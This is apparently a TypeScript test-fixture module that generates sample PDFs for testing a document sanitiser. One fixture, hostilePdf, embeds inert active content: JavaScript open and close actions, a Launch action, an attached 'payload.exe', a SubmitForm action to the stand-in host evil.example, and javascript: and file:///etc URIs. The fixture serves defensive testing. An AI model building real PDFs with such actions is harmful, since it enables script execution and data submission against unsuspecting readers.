import {
  type PDFDict,
  PDFDocument,
  PDFHexString,
  PDFName,
  type PDFRef,
  PDFString,
  StandardFonts,
} from 'pdf-lib';
import sharp from 'sharp';

export async function textPdf(pages: readonly string[]): Promise<Buffer> {
  const document = await PDFDocument.create();
  const font = await document.embedFont(StandardFonts.Helvetica);
  for (const text of pages) {
    const page = document.addPage([300, 300]);
    if (text !== '') {
      page.drawText(text, { x: 20, y: 150, size: 18, font });
    }
  }
  return Buffer.from(await document.save());
}

/** One page with one large, grainy photo. */
export async function photoPdf(): Promise<Buffer> {
  const noise = { type: 'gaussian', mean: 128, sigma: 20 } as const;
  const photo = await sharp({
    create: { width: 2400, height: 1800, channels: 3, background: '#888', noise },
  })
    .blur(2)
    .jpeg({ quality: 95 })
    .toBuffer();
  const document = await PDFDocument.create();
  const page = document.addPage([400, 300]);
  page.drawImage(await document.embedJpg(photo), { x: 0, y: 0, width: 400, height: 300 });
  return Buffer.from(await document.save());
}

/** One page carrying every kind of active content the sanitiser must take out. */
export async function hostilePdf(): Promise<Buffer> {
  const document = await PDFDocument.create();
  const page = document.addPage([300, 300]);
  const { context } = document;
  const script = (marker: string): PDFDict =>
    context.obj({ S: 'JavaScript', JS: PDFString.of(`app.alert("${marker}")`) });
  document.catalog.set(PDFName.of('OpenAction'), context.register(script('OPENSECRET')));
  document.catalog.set(PDFName.of('AA'), context.obj({ WC: script('CLOSESECRET') }));
  page.node.set(PDFName.of('AA'), context.obj({ O: script('PAGESECRET') }));
  document.addJavaScript('doc', 'app.alert("NAMESECRET")');
  await document.attach(Buffer.from('EMBEDSECRET'), 'payload.exe', {
    mimeType: 'application/octet-stream',
  });
  const annotation = (action: object): PDFRef =>
    context.register(
      context.obj({ Type: 'Annot', Subtype: 'Link', Rect: [0, 0, 10, 10], A: action as never }),
    );
  page.node.set(
    PDFName.of('Annots'),
    context.obj([
      annotation({ S: 'Launch', F: PDFString.of('LAUNCHSECRET.exe') }),
      annotation({ S: 'SubmitForm', F: PDFString.of('http://evil.example/SUBMITSECRET') }),
      annotation({ S: 'URI', URI: PDFString.of('javascript:alert("URISECRET")') }),
      annotation({ S: 'URI', URI: PDFHexString.fromText('file:///etc/HEXSECRET') }),
      annotation({ S: 'URI', URI: PDFString.of('https://claw-ai.co/kept') }),
      context.register(
        context.obj({ Type: 'Annot', Subtype: 'FileAttachment', Rect: [0, 0, 5, 5] }),
      ),
    ]),
  );
  document.setAuthor('AUTHORSECRET');
  return Buffer.from(await document.save({ useObjectStreams: false }));
}

/** Page 2 is confidential, and the document says so in every place outside the page itself. */
export async function secretPagePdf(): Promise<Buffer> {
  const document = await PDFDocument.create();
  const font = await document.embedFont(StandardFonts.Helvetica);
  const [publicPage, secretPage] = [document.addPage([300, 300]), document.addPage([300, 300])];
  publicPage.drawText('PUBLIC', { x: 20, y: 150, size: 18, font });
  secretPage.drawText('SECRETBODY', { x: 20, y: 150, size: 18, font });
  const { context, catalog } = document;
  const outlines = context.nextRef();
  const item = context.register(
    context.obj({
      Title: PDFString.of('SECRETBOOKMARK of Jane Doe'),
      Parent: outlines,
      Dest: [secretPage.ref, PDFName.of('Fit')],
    }),
  );
  context.assign(
    outlines,
    context.obj({ Type: 'Outlines', First: item, Last: item, Count: 1 }) as PDFDict,
  );
  catalog.set(PDFName.of('Outlines'), outlines);
  const element = context.register(
    context.obj({
      Type: 'StructElem',
      S: 'Figure',
      Pg: secretPage.ref,
      Alt: PDFString.of('SECRETALT chart of Jane'),
      ActualText: PDFString.of('SECRETACTUAL 90000'),
    }),
  );
  catalog.set(
    PDFName.of('StructTreeRoot'),
    context.register(context.obj({ Type: 'StructTreeRoot', K: [element] })),
  );
  catalog.set(PDFName.of('MarkInfo'), context.obj({ Marked: true }));
  catalog.set(
    PDFName.of('Names'),
    context.obj({
      Dests: {
        Names: [PDFString.of('SECRETDEST'), context.obj([secretPage.ref, PDFName.of('Fit')])],
      },
    }),
  );
  catalog.set(
    PDFName.of('PageLabels'),
    context.obj({ Nums: [1, { P: PDFString.of('SECRETLABEL') }] }),
  );
  // A link on the page that stays, straight to the page that goes.
  publicPage.node.set(
    PDFName.of('Annots'),
    context.obj([
      context.obj({
        Type: 'Annot',
        Subtype: 'Link',
        Rect: [0, 0, 9, 9],
        P: publicPage.ref,
        Dest: [secretPage.ref, PDFName.of('Fit')],
      }),
    ]),
  );
  const field = document.getForm().createTextField('SECRETFIELD');
  field.setText('SECRETVALUE');
  field.addToPage(secretPage, { x: 20, y: 20, width: 100, height: 20 });
  return Buffer.from(await document.save({ useObjectStreams: false }));
}

/** A 600 point page cropped to its lower left 200 points, with text outside the crop. */
export async function croppedPdf(crop: readonly number[] = [0, 0, 200, 200]): Promise<Buffer> {
  const document = await PDFDocument.create();
  const page = document.addPage([600, 600]);
  page.drawRectangle({ x: 300, y: 400, width: 100, height: 100 });
  page.node.set(PDFName.of('CropBox'), document.context.obj([...crop]));
  return Buffer.from(await document.save());
}

export async function formPdf(xfa = false): Promise<Buffer> {
  const document = await PDFDocument.create();
  const page = document.addPage([400, 400]);
  const form = document.getForm();
  form.createTextField('name').addToPage(page, { x: 20, y: 300, width: 200, height: 20 });
  form.createCheckBox('agree').addToPage(page, { x: 20, y: 250, width: 15, height: 15 });
  const list = form.createDropdown('city');
  list.addOptions(['Cairo', 'Paris']);
  list.addToPage(page, { x: 20, y: 200, width: 100, height: 20 });
  if (xfa) {
    form.acroForm.dict.set(PDFName.of('XFA'), PDFString.of('<xdp/>'));
  }
  return Buffer.from(await document.save({ updateFieldAppearances: !xfa }));
}
